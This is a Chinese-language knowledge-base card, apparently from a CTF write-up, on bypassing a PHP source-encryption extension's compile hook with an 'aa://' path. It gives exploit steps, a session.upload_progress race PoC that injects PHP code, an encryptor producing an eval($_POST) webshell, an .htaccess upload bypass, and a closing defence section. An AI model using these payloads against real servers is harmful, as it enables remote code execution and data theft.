---
id: web-php-file-inclusion-encrypted-source-hook-scheme-strstr-skip-decrypt
title: PHP 源码加密扩展的编译 hook 用 strstr 判断文件名是否含 :// 来跳过解密：给文件名加未注册 scheme 前缀（aa://../../..）即走原版编译，直接执行本地文件
type: scenario
domain: web
path: web/php/file-inclusion
technique: encrypted-source-hook-scheme-strstr-skip-decrypt
tags:
- php
- lfi
- source-encryption
- include-hook
- php-stream-wrapper
- session-upload-progress
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1456
  verified_at: '2026-12-21T05:19:51+08:00'
  notes: 已对照原文对应 PHP 文件包含题非预期解与图片 42 核对：so 编译 hook 的 if(!strstr(filename, '://')) 跳过解密、sub_3580 解密、encode/decode 的 16 字节 <QQ 头 + zlib + AES-256-CBC(md5 口令, iv=key[:16]) + XOR 0x9A 至首个 0 字节格式、aa://../../../../var/lib/php/sessions/sess_<SID> 直通包含 session、session.upload_progress 竞争与 .htaccess 预期解路线均与原文一致；硬编码口令与 flag 文件名未入卡。
url: /docs/web/php/file-inclusion/web-php-file-inclusion-encrypted-source-hook-scheme-strstr-skip-decrypt/
draft: false
kb_aliases:
- 源码加密扩展伪协议跳过解密
- strstr :// 判断绕过
- aa:// 直通编译
- include hook 绕过解密
- 加密 PHP 源码 hook 绕过
---

## 一句话结论

当 PHP 装了源码加密扩展（重写 `zend_compile_file` 这类编译 hook：对本地文件先 fopen、解密、再把 file_handle 换成解密后的内容交给原编译器）时，为了兼容 `php://filter` 等伪协议，扩展用 `!strstr(filename, "://")` 判断——只要文件名里含 `://` 就跳过解密、直接调原版 `org_compile_file`。于是让 include 的文件名带上任意 `://`（原文用未注册 scheme 的 `aa://../../../../var/lib/php/sessions/sess_<PHPSESSID>`），就命中直通分支并按相对路径打开该本地文件直接编译：配合 session.upload_progress 写进 session 文件的 `<?php ... ?>` 片段即可 RCE 读 flag。

## 原理

- **编译 hook 伪代码（原文逆向截图）**：

```c
v2 = *(const char **)(a1 + 8);                     // file_handle->filename
if ( !strstr(*(const char **)(a1 + 8), "://") ) {  // 不含 "://" 才走解密
    v6 = fopen(v2, "rb+");
    if (v6 || (v9 = zend_fopen(*(_QWORD *)(a1 + 8), a1 + 16, ...))) {
        v7 = *(_DWORD *)a1;
        if ( *(_DWORD *)a1 == 2 ) fclose(*(FILE **)(a1 + 24));
        v8 = sub_3580(v6);                         // 读入并解密
        *(_DWORD *)a1 = 2;                         // 改 file_handle 类型
        *(_QWORD *)(a1 + 24) = v8;                 // 挂上解密后的内容
    }
}
...
return org_compile_file(a1, a2);                   // 原版编译器
```

- **判断缺陷**：只看 `strstr(filename, "://")` 是否为 NULL，不校验 scheme 是否已注册、也不做 realpath；任意"scheme://"开头的字符串（如 `aa://`）都会命中跳过解密分支，把原样的文件名交给 PHP 原生编译流程。原文实测 `?f=aa://../../../../var/lib/php/sessions/sess_<PHPSESSID>` 被按相对路径解析到 session 文件并执行其中的 PHP 代码。
- **加密格式（从扩展逆向，供读源码/写加密 shell 用）**：
  - 16 字节头：`struct '<QQ'` = 明文长度 srclen、加密体长度 dstlen；
  - 主体：`zlib.compress(AES-256-CBC(明文按 '0' 补齐 16 字节))`，key = `md5(硬编码口令).hexdigest()`（32 字节 ASCII），iv = key[:16]；
  - 最外层混淆：从头逐字节异或 0x9A，直到遇到 0x00 字节为止，从该 0 字节起原样追加剩余部分。
- **为什么必须绕过解密**：session 文件里只有 `upload_progress_<?php ... ?>` 这一小段可控，其余是未加密的 session 序列化文本，走扩展解密会报错；用 `://` 直通分支才能让原生编译器直接编译 session 文件里的 `<?php` 片段。
- **session.upload_progress 写片段**：`session.upload_progress.enabled=On` 时，multipart 上传中的 `PHP_SESSION_UPLOAD_PROGRESS` 字段值（连同 `upload_progress_` 前缀）会写入 `sess_<PHPSESSID>`；`cleanup=On` 时写入后很快被清理，需要上传与 include 并发竞争。

## 触发条件

- PHP 安装并启用了基于 `zend_compile_file` hook 的源码加密扩展（加密后的 .php 在磁盘上是密文、扩展在编译前解密），且 hook 以 `strstr(filename, "://")` 方式对伪协议放行；
- 应用有可控的 include/require 文件名参数（LFI），且能 include 到 session 文件等本地路径；
- `session.upload_progress.enabled=On`（或另有往本地文件写 PHP 代码的途径：日志、上传、临时文件等）；
- `cleanup=On` 时需能并发竞争（并发请求 + 循环重试）。

## 利用步骤

1. 用 LFI 读 `phpinfo.php`，确认 `session.upload_progress.enabled=On`、`cleanup=On`；读 `/etc/php/5.6/apache2/php.ini` 与扩展目录（如 `/usr/lib/php/20131226/`）找到加密扩展 so。
2. 逆向该 so 的编译 hook：确认 `!strstr(filename, "://")` 分支结构与 `sub_3580` 解密流程；推出加密格式（`<QQ` 头 + XOR 0x9A 到首个 0 字节 + zlib + AES-CBC）。
3. 固定一个 PHPSESSID，用 session.upload_progress 竞争脚本持续 POST 上传：`PHP_SESSION_UPLOAD_PROGRESS` 字段值填 `<?php echo file_get_contents('/tmp/flag_...');?>`，同时带正常图片字段让上传真正开始。
4. 并发循环请求 LFI：`?f=aa://../../../../var/lib/php/sessions/sess_<PHPSESSID>`，命中时页面输出 flag（session 文件里的 PHP 片段被直通编译执行）。
5. 若要上传加密 webshell（预期解路线）：上传黑名单是 `in_array($ext, $blackext)` 区分大小写 → 用 `.PHP` 等大小写变体绕过；目录里 `.htaccess` 被关了 php 引擎 → 先上传自制 `.htaccess`（`AddType application/x-httpd-php .xxx` + `php_flag engine 1`），再上传按上述格式加密的 shell（扩展名 `.xxx`），由扩展正常解密后执行。

## PoC

竞争拿 flag 的核心片段（原文 SessionUpload.py / include.py 化简）：

```python
import requests
BASE = "http://target:52872/"
sid = "qc2kavok..."                                # 固定 PHPSESSID

# 1) 持续上传：PHP_SESSION_UPLOAD_PROGRESS 的值会被写进 sess_<sid>
files = {
    "PHP_SESSION_UPLOAD_PROGRESS": (None, "<?php echo file_get_contents('/tmp/flag_xxx');?>"),
    "upload": ("tmp.jpg", open("tmp.png", "rb"), "image/png"),
    "submit": (None, "submit"),
}
requests.post(BASE + "?f=upload_xxx.php", files=files, headers={"Cookie": "PHPSESSID=" + sid})

# 2) 并发循环：?f=aa://../../.. 命中 "://" 直通分支，直接编译 session 文件
r = requests.get(BASE + "?f=aa://../../../../var/lib/php/sessions/sess_" + sid)
if "flag" in r.text:
    print(r.text)
```

加密格式（写加密 shell 时用，Python）：

```python
import struct, zlib, hashlib
from Crypto.Cipher import AES

content = b"<?php echo 'Works!'; eval($_POST['a']); ?>"     # 补齐 16 字节
content += b"0" * ((16 - len(content) % 16) % 16)
key = hashlib.md5(b"<hardcoded-password>").hexdigest()      # 32 字节 ASCII
iv = key[:16]
buf1 = zlib.compress(AES.new(key, AES.MODE_CBC, iv).encrypt(content))
i, buf0 = 0, b""
while buf1[i]:                                             # 异或 0x9A 直到遇到 0x00
    buf0 += bytes([buf1[i] ^ 0x9A]); i += 1
buf0 += buf1[i:]
open("shell.xxx", "wb").write(struct.pack("<QQ", len(content), len(buf0)) + buf0)
```

## 变体与关联

- 关联（伪协议/源码加密绕过类）：[[web-php-file-inclusion-php-filter-base64-source-read]]、[[web-php-file-inclusion-php-filter-resource-check-bypass]]、[[web-php-file-inclusion-php-filter-resource-inject-traversal]]、[[web-php-file-inclusion-data-base64-keyword-waf-bypass]]；
- 关联（session.upload_progress 写入）：[[web-php-file-inclusion-session-upload-progress-lfi-shell]]、[[web-php-file-inclusion-session-poisoning-sess-file]]、[[web-generic-auth-php-session-upload-progress-isset-gate-bypass]]；
- 关联（加密扩展 hook 逆向）：[[code-analysis-reverse-unpacking-php-extension-encrypted-compile-file-hook-dump]]、[[code-analysis-reverse-unpacking-php-sourceguardian-oparray-dump-vld-hook]]、[[code-analysis-reverse-unpacking-php-beast-extension-header-aes-key]]；
- 关联（上传绕过）：[[web-php-file-inclusion-htaccess-auto-prepend-base64-filter]]、[[web-php-file-inclusion-htaccess-self-include-dirty-bypass]]。
- 变体：若 `://` 分支没有，可尝试让 filename 走 `php://filter` 的 `resource=` 指向本地文件（但通常会被解密逻辑再次处理）；其它 hook 可能用 `strncmp(filename, "php://", 6)` 白名单，则改用 `PHP://`、`pHp://` 等大小写或 `compress.zlib://` 等已注册 wrapper 绕过。
- 边界：未注册的 `aa://` 能被原生编译流程当相对路径打开是原文实测现象（PHP 版本相关行为），其它环境需验证；session 文件路径/cleanup 行为随 php.ini 不同。

## 检测与防御

- 加密扩展的跳过判断改为对已知安全 wrapper 白名单（`php://`、`file://` 等）精确匹配，而不是 `strstr("://")` 反向判断；对 include 的文件名做 `realpath` 与 allowlist 目录校验。
- 关闭 `session.upload_progress.enabled`（或 `cleanup=On` 并限制上传进度写入），避免任意请求可往 session 文件写内容。
- 上传目录禁用 `.htaccess`（`AllowOverride None`）、扩展名黑名单不区分大小写并用白名单替代；上传文件重命名。
- 代码审计：include 参数必须来自服务端枚举，不接受用户直接传路径；对 session 文件路径、临时目录的 include 做拦截。
